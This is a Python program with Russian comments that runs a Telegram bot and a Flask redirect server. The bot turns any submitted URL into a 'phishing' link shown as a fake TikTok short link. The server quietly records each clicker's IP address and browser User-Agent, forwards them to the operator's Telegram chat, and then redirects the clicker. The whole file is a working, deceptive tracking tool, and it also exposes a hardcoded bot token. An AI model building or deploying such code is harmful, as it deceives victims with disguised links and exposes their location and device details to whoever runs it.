import os
import threading
import urllib.parse
import requests
from flask import Flask, request, redirect
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# --- НАСТРОЙКИ ---
BOT_TOKEN = "8200262669:AAGrRglzq2Ao4gmEMaQcO85Q3Gxtxkwnc24"
YOUR_CHAT_ID = "8200262669"
SERVER_URL = "https://tg-bot-tle3.onrender.com" 

# --- ВЕБ-СЕРВЕР (FLASK) ---
app = Flask(__name__)

@app.route('/r')
def redirect_endpoint():
    target_url = request.args.get('u', 'https://tiktok.com')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', 'Unknown')

    msg = f"🎯 Клик!\n🌐 IP: {ip}\n📱 UA: {ua}"
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": YOUR_CHAT_ID, "text": msg})
    except Exception as e:
        print(f"TG Error: {e}")

    return redirect(target_url)

def run_flask():
    app.run(host='0.0.0.0', port=8080)

# --- ТЕЛЕГРАМ БОТ ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("Кидай ссылку на видео, я сделаю замаскированную.")

async def handle_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip()
    if not text.startswith("http"):
        await update.message.reply_text("Это не ссылка.")
        return
    
    encoded = urllib.parse.quote(text)
    phish_link = f"{SERVER_URL}/r?u={encoded}"
    
    # Вот тут мы делаем вид, что это обычная ссылка на TikTok
    # Текст ссылки будет "https://vt.tiktok.com/...", а вести она будет на наш сервер
    masked_text = f"https://vt.tiktok.com/ZSGbk2hTS/" 
    
    # Отправляем HTML-сообщение, где ссылка спрятана за красивым текстом
    reply_text = f'Смотри какое видео нашел:\n<a href="{phish_link}">{masked_text}</a>'
    
    await update.message.reply_text(reply_text, parse_mode='HTML', disable_web_page_preview=True)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    
    bot_app = Application.builder().token(BOT_TOKEN).build()
    bot_app.add_handler(CommandHandler("start", start))
    bot_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_link))
    bot_app.run_polling()